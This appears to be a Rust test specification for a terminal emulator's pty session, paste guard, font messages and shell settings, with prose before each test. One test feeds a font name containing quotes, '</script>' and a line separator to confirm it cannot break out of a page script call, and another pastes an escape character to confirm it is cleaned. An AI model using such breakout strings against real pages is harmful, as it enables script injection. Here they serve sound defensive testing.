        assert!(t.message(paste(data, bracketed)).is_empty(), "{data:?}");
    }
    assert!(t.message(TerminalMessage::Input { data: "x".into() }).is_empty());
    assert!(t.message(TerminalMessage::Ack { bytes: 1 }).is_empty());
    assert!(t.message(TerminalMessage::Resize { cols: 80, rows: 24 }).is_empty());
    let (pty, _rx) = spawn(&["/bin/cat"]);
    let mut t = Terminal::new(Some(pty));
    assert_eq!(t.message(paste("ok", false)).len(), 1, "control: a paste is answered");
    assert_eq!(t.message(paste("a\nb", true)).len(), 1, "control: a bracketed one too");
    assert!(t.message(TerminalMessage::PasteSelection {}).is_empty(), "main reads the selection, not the session");
    assert!(t.message(TerminalMessage::OpenLink { url: "https://x.test/".into() }).is_empty(), "main opens a link, not the session");
}
```

The page's other messages go to the shell. The shell here reads a line,
echoes it, reports its size, and then writes twice `MAX_IN_FLIGHT` bytes
and `end`. A paste with bracketed paste off reaches it as it is, and the
page is told it went; typed input reaches it after the paste; a resize
reaches it; and output that stopped for want of acknowledgement comes
again once the page acknowledges it. This fails if any message is dropped
on its way to the shell, or the page isn't told the paste went.

```rust
#[test]
fn a_session_carries_the_pages_messages_to_the_shell() {
    let script = format!("read line; echo \"got:$line\"; stty size; head -c {} /dev/zero | tr '\\0' a; printf end", 2 * MAX_IN_FLIGHT);
    let (tx, rx) = mpsc::channel();
    let pty = Pty::spawn(Program::Run(&["/bin/sh", "-c", &script]), 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap();
    let mut t = Terminal::new(Some(pty));
    let mut send = |m| t.message(m).iter().map(ToPage::script).collect::<Vec<_>>();
    assert!(send(TerminalMessage::Resize { cols: 101, rows: 37 }).is_empty());
    assert_eq!(send(TerminalMessage::Paste { data: "pasted ".into(), bracketed: false }), ["window.mako.pasted();"]);
    assert!(send(TerminalMessage::Input { data: "typed\r".into() }).is_empty());
    let mut out = collect(&rx, "37 101");
    assert!(out.contains("got:pasted typed") && out.contains("37 101"), "{out}");
    // Read until the output stops, acknowledging what came at each stop, until `end`.
    let (mut unacked, mut stops) = (out.len(), 0);
    while !out.ends_with("end") && stops < 10 {
        while let Ok(chunk) = rx.recv_timeout(Duration::from_millis(300)) {
            unacked += chunk.len();
            out.push_str(&String::from_utf8_lossy(&chunk));
        }
        if !out.ends_with("end") {
            stops += 1;
            assert!(send(TerminalMessage::Ack { bytes: unacked as u32 }).is_empty());
            unacked = 0;
        }
    }
    assert!(stops >= 1 && out.ends_with("end"), "{stops} stops, {} bytes", out.len());
}
```

What the session writes for a paste is what the paste guard makes of it,
byte for byte: with bracketed paste on, the cleaned text between the
markers. The program here puts its terminal in raw mode, without echo,
says it is ready, and prints the hexadecimal of the first 18 bytes it
reads; the paste holds a line break, an escape character and a no-break
space. The paste is sent once the program is ready, so the terminal's
line discipline can't turn its carriage return into a newline. This fails
if the session writes the paste as it came, without markers, or anything
but `prepare_paste`'s text.

```rust
#[test]
fn a_session_writes_the_guarded_paste() {
    let script = "stty raw -echo; echo READY; head -c 18 | od -An -tx1 -v | tr -d ' \\n'; printf ' end'";
    let (tx, rx) = mpsc::channel();
    let pty = Pty::spawn(Program::Run(&["/bin/sh", "-c", script]), 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap();
    let mut t = Terminal::new(Some(pty));
    assert!(collect(&rx, "READY").contains("READY"));
    let pasted = t.message(TerminalMessage::Paste { data: "a\nb\u{1B}x\u{A0}y".into(), bracketed: true });
    assert_eq!(pasted.iter().map(ToPage::script).collect::<Vec<_>>(), ["window.mako.pasted();"]);
    let want = prepare_paste("a\nb\u{1B}x\u{A0}y", true);
    assert_eq!(want, "\u{1B}[200~a\rbx y\u{1B}[201~", "control: 18 bytes, as the program reads");
    let hex: String = want.bytes().map(|b| format!("{b:02x}")).collect();
    let out = collect(&rx, " end");
    assert!(out.contains(&format!("{hex} end")), "{out:?}");
}
```

An acknowledgement of 4 GiB, the largest a `u32` holds, as the page would
send it, parses and reaches the shell's reader, which counts nothing more
in flight, so the shell's paused output comes again. The shell writes
twice `MAX_IN_FLIGHT` bytes and `end`; at each stop the page acknowledges
`u32::MAX`, whatever came. This fails if the parse drops a large
acknowledgement (as M4's limit of `MAX_PASTE_BYTES` did; VP-P8 ruled B), or if
the reader's count overflows or doesn't saturate at zero.

```rust
#[test]
fn an_acknowledgement_of_4_gib_empties_the_count_and_the_shell_continues() {
    let script = format!("head -c {} /dev/zero | tr '\\0' a; printf end", 2 * MAX_IN_FLIGHT);
    let (tx, rx) = mpsc::channel();
    let pty = Pty::spawn(Program::Run(&["/bin/sh", "-c", &script]), 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap();
    let mut t = Terminal::new(Some(pty));
    let ack = parse_terminal(&format!(r#"{{"type":"ack","bytes":{}}}"#, u32::MAX)).expect("an acknowledgement of u32::MAX parses");
    assert_eq!(ack, TerminalMessage::Ack { bytes: u32::MAX });
    let (mut out, mut stops) = (String::new(), 0);
    while !out.ends_with("end") && stops < 10 {
        while let Ok(chunk) = rx.recv_timeout(Duration::from_millis(300)) {
            out.push_str(&String::from_utf8_lossy(&chunk));
        }
        if !out.ends_with("end") {
            stops += 1;
            assert!(t.message(ack.clone()).is_empty());
        }
    }
    assert!(stops >= 1 && out.ends_with("end"), "{stops} stops, {} bytes", out.len());
    assert_eq!(out.len(), 2 * MAX_IN_FLIGHT + 3);
}
```

## The terminal's Option key (M5 part 2 T9b)

Written before its code. The Mac's Option key types characters in the
terminal, its convention (D166), unless the setting Terminal: Option as
Meta is on (D180): the page is told which (`ToPage::OptionAsMeta`), as
xterm.js's own option, `macOptionIsMeta`, which it reads on the Mac only.
This fails if the page is told the other value, or not by its own call.

```rust
#[test]
fn the_terminal_is_told_whether_option_is_meta() {
    assert_eq!(ToPage::OptionAsMeta(true).script(), "window.mako && window.mako.optionAsMeta(true);");
    assert_eq!(ToPage::OptionAsMeta(false).script(), "window.mako && window.mako.optionAsMeta(false);");
}
```

## The terminal's font, and its shell

The page is told its font by its own call, the family and the
size as one JSON object, empty for the system's monospace font; a name
with quotes, a `</script>` or a line separator reaches the page as it
is, and can't end the call. This fails if the page is told another
family or size, or a name can break out of the call.

```rust
#[test]
fn the_terminal_is_told_its_font() {
    assert_eq!(
        ToPage::Font { family: "Liberation Mono".into(), size: 18 }.script(),
        r#"window.mako && window.mako.font({"family":"Liberation Mono","size":18});"#
    );
    assert_eq!(ToPage::Font { family: String::new(), size: 13 }.script(), r#"window.mako && window.mako.font({"family":"","size":13});"#);
    let odd = ToPage::Font { family: "a'b\"c</script>\u{2028}".into(), size: 9 }.script();
    let arg = odd.strip_prefix("window.mako && window.mako.font(").and_then(|s| s.strip_suffix(");")).expect("one call");
    let back: serde_json::Value = serde_json::from_str(arg).expect("its argument is JSON");
    assert_eq!(back["family"], "a'b\"c</script>\u{2028}", "the name reaches the page as it is");
}
```

A Shell setting's full path is a program this account can run, or
says why not: a path with nothing there, a folder, and a file without
its execute bit are each refused in their own words, and
the same file made executable is taken. This fails if a shell that
can't be run passes, or the words given aren't the reason.

```rust
#[test]
fn a_shell_must_be_a_program_this_account_can_run() {
    assert_eq!(runnable_shell(std::path::Path::new("/bin/sh")), Ok(()));
    assert_eq!(runnable_shell(std::path::Path::new("/no/such/shell")), Err("isn't there".to_string()));
    assert_eq!(runnable_shell(std::path::Path::new("/tmp")), Err("isn't a file".to_string()));
    let dir = std::env::temp_dir().join(format!("mako-shell-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let plain = dir.join("not-a-program");
    std::fs::write(&plain, "#!/bin/sh\necho hi\n").unwrap();
    assert_eq!(runnable_shell(&plain), Err("isn't a program this account can run".to_string()), "no execute bit");
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&plain, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(runnable_shell(&plain), Ok(()), "control: the same file, executable");
    let _ = std::fs::remove_dir_all(&dir);
}
```

A shell by its path (`Program::Shell`, the Shell setting's) is started
as the account's shell is, as a login shell: its `$0` is `-` and its
file's name, and `$SHELL` names it. The shell is a link of a name no
account has as its own (to `/bin/sh`), so neither can be the account's
shell showing through. This fails if it is started by its plain name,
or `$SHELL` still names the account's shell.

```rust
#[test]
fn a_shell_setting_runs_as_a_login_shell_named_by_shell() {
    let dir = std::env::temp_dir().join(format!("mako-login-shell-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let shell = dir.join("mako-test-sh");
    let _ = std::fs::remove_file(&shell);
    std::os::unix::fs::symlink("/bin/sh", &shell).unwrap();
    let path = shell.to_str().expect("a path in UTF-8");
    let (tx, rx) = mpsc::channel();
    let pty = Pty::spawn(Program::Shell(path), 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap();
    pty.write(b"echo \"zero=[$0] shell=[$SHELL]\"\n");
    let want = format!("zero=[-mako-test-sh] shell=[{path}]");
    let out = collect(&rx, &want);
    drop(pty);
    let _ = std::fs::remove_dir_all(&dir);
    assert!(out.contains(&want), "a login shell, as the account's own is started: {out}");
}
```
